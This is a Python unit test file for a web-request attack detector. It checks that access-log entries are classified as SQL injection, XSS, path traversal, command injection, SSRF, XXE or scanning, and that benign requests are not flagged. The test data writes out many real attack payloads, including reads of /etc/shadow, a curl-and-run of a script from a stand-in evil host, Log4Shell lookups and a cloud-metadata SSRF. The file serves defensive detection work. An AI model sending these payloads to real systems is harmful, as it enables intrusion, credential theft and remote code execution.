import time
import unittest

from guardian.parsers import AccessLog
from guardian.rules import inspect, normalize

ATTACKS = {
    "sqli": [
        "/item?id=1%20UNION%20SELECT%20username,password%20FROM%20users",
        "/item?id=1+union+all+select+null,null,null--",
        "/item?id=1/**/UNION/**/SELECT/**/1,2,3",
        "/item?id=1/*!50000UNION*//*!50000SELECT*/1,2,3",
        "/login?user=admin'%20OR%20'1'='1",
        "/login?user=admin%2527%2520OR%25201%253D1--",
        "/item?id=1'%20AND%201=1--%20-",
        "/item?id=1%20AND%201=1",
        "/item?id=1'%20AND%20SLEEP(5)--",
        "/item?id=1;WAITFOR%20DELAY%20'0:0:5'--",
        "/item?id=1%20AND%20extractvalue(1,concat(0x7e,version()))",
        "/item?id=1';DROP%20TABLE%20users;--",
        "/item?id=(select%20table_name%20from%20information_schema.tables)",
        "/item?id=1%20or%20pg_sleep(10)",
    ],
    "nosqli": ["/login?user[$ne]=x&pass[$ne]=x", "/api?filter={%22$where%22:%221%22}"],
    "xss": [
        "/search?q=%3Cscript%3Ealert(1)%3C/script%3E",
        "/search?q=%3Cimg%20src=x%20onerror=alert(1)%3E",
        "/search?q=%22%3E%3Csvg/onload=alert(1)%3E",
        "/go?u=javascript:alert(1)",
    ],
    "lfi": [
        "/download?f=../../../../etc/passwd",
        "/download?f=..%2f..%2f..%2fetc%2fshadow",
        "/download?f=....//....//%65tc/passwd/../../etc/passwd",
        "/static/..%252f..%252f..%252fboot.ini",
    ],
    "rce": [
        "/ping?host=127.0.0.1;cat%20/etc/issue",
        "/ping?host=x%7Cwhoami",
        "/ping?host=$(curl%20http://evil.example/x.sh)",
        "/?x=${jndi:ldap://evil.example/a}",
        "/?x=${${lower:j}ndi:ldap://evil.example/a}",
        "/index.php?page=php://filter/convert.base64-encode/resource=index",
        "/?name={{7*7}}",
        "/?class.module.classLoader.resources.context=1",
    ],
    "ssrf": ["/fetch?url=http://169.254.169.254/latest/meta-data/", "/fetch?url=http://localhost:6379/"],
    "xxe": ["/x?d=%3C!DOCTYPE%20a%20[%3C!ENTITY%20b%20SYSTEM%20%22file:///x%22%3E]%3E"],
    "probe": ["/.env", "/.git/config", "/backup.sql", "/phpmyadmin/", "/wso.php"],
}

NORMAL = [
    "/", "/index.html", "/robots.txt", "/favicon.ico", "/.well-known/acme-challenge/abc123",
    "/search?q=select+a+gift+from+our+shop", "/search?q=union+select+committee+meeting",
    "/search?q=how+to+drop+a+table+in+word", "/search?q=O'Brien", "/search?q=rock+'n'+roll",
    "/search?q=cats+and+dogs", "/search?q=5+or+6+people", "/search?q=it's+1=1+obviously",
    "/search?q=sleep+(8)+hours", "/search?q=javascript+tutorial", "/search?q=C%2B%2B+%26+C%23",
    "/blog/how-to-order-by-phone", "/blog/insert-into-your-schedule", "/blog/script-writing-tips",
    "/products?sort=price&order=desc&page=2", "/products?ids=1,2,3,4", "/products?price[gte]=10&price[lte]=50",
    "/api/v1/users?filter=name:eq:Sam&include=posts,comments", "/api/items?where=status%3Dopen",
    "/callback?code=4/0AX4XfWh&state=xyz&scope=email%20profile", "/redirect?to=https://example.com/a?b=c",
    "/login?next=/account/settings", "/wp-content/uploads/2026/12/photo.jpg", "/wp-admin/admin-ajax.php?action=heartbeat",
    "/assets/app.min.js?v=1.2.3", "/a/../b/style.css", "/docs/etc/hosting", "/search?q=cat+food%3B+dog+food",
    "/search?q=%E6%97%A5%E6%9C%AC%E8%AA%9E", "/calc?expr=1-1", "/t?utm_source=x&utm_medium=email&gclid=Cj0KCQ",
    "/search?q=who+am+i%3F", "/backups-explained", "/search?q=%3C3+love", "/search?q=a+%3C+b+and+b+%3E+c",
    "/graphql?query={user(id:1){name}}", "/search?q=price+is+%245+%7C+id+required", "/news?title=Shell+to+close+plant",
]
BROWSER = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0 Safari/537.36"


def line(target, ip="198.51.100.7", status=200, agent=BROWSER, method="GET", when=None):
    stamp = time.strftime("%d/%b/%Y:%H:%M:%S +0000", time.gmtime(when or time.time()))
    return f'{ip} - - [{stamp}] "{method} {target} HTTP/1.1" {status} 512 "-" "{agent}"'


class Rules(unittest.TestCase):
    def test_attacks_are_caught(self):
        for category, targets in ATTACKS.items():
            for target in targets:
                with self.subTest(target=target):
                    self.assertIn(category, {r.category for r in inspect(target, BROWSER)})

    def test_normal_requests_are_ignored(self):
        for target in NORMAL:
            with self.subTest(target=target):
                self.assertEqual([r.id for r in inspect(target, BROWSER)], [])

    def test_attack_tools(self):
        self.assertEqual(inspect("/", "sqlmap/1.8#stable")[0].score, 100)
        for agent in (BROWSER, "Googlebot/2.1", "curl/8.5.0", "python-requests/2.32", "UptimeRobot/2.0"):
            self.assertEqual(inspect("/", agent), [])

    def test_payload_in_user_agent(self):
        self.assertEqual(inspect("/", "${jndi:ldap://evil.example/x}")[0].id, "rce-log4shell")

    def test_no_slow_patterns(self):
        for bad in ("'" * 8000, "union select " * 600, "<a " * 2700, "../" * 2700, "${" * 4000, "(" * 8000,
                    "a' or " * 1300, "<img " + "x" * 8000, "select " * 1100, "=" * 8000, "/*" * 4000, "%25" * 2700,
                    "cast(" * 1600, "{{" * 4000, "<!entity" * 1000, ";" * 8000, "sleep" * 1600, "' " * 4000):
            began = time.perf_counter()
            inspect(bad, bad, bad)
            self.assertLess(time.perf_counter() - began, 1.0, bad[:12])

    def test_normalize_layers(self):
        self.assertEqual(normalize("%2527"), "'")
        self.assertEqual(normalize(r"\x27 OR"), "' OR")


class Access(unittest.TestCase):
    def test_event_fields(self):
        [event] = AccessLog().parse(line(ATTACKS["sqli"][0], status=500))
        self.assertEqual((event.kind, event.severity, event.ip), ("sqli", "high", "198.51.100.7"))

    def test_vhost_and_ipv6_and_garbage(self):
        log = AccessLog()
        self.assertEqual(len(log.parse("shop.example:443 " + line("/.env", ip="2001:db8::5"))), 1)
        for junk in ("", "not a log line", '1.2.3.4 - - [x] "', "999.1.1.1" + line("/.env")[12:], line("/")[:40]):
            self.assertEqual(log.parse(junk), [])

    def test_hidden_page_scan_needs_many_different_pages(self):
        log = AccessLog()
        same = [e for n in range(200) for e in log.parse(line("/missing.png", status=404))]
        self.assertEqual(same, [])
        many = [e.kind for n in range(45) for e in log.parse(line(f"/p{n}", status=404, ip="198.51.100.8"))]
        self.assertEqual(many, ["scan"])

    def test_login_guessing_and_flood(self):
        log = AccessLog()
        kinds = [e.kind for n in range(20) for e in log.parse(line("/wp-login.php", method="POST"))]
        self.assertEqual([k for k in kinds if k != "guess"], ["bruteforce"])
        self.assertEqual(kinds.count("guess"), 20)  # every wrong password, for the count over a whole day
        now = time.time()
        slow = [e for n in range(1500) for e in log.parse(line("/", ip="198.51.100.9", when=now + n))]
        self.assertEqual(slow, [])
        fast = [e.kind for n in range(1000) for e in log.parse(line("/", ip="198.51.100.10"))]
        self.assertEqual(fast, ["flood"])


if __name__ == "__main__":
    unittest.main()
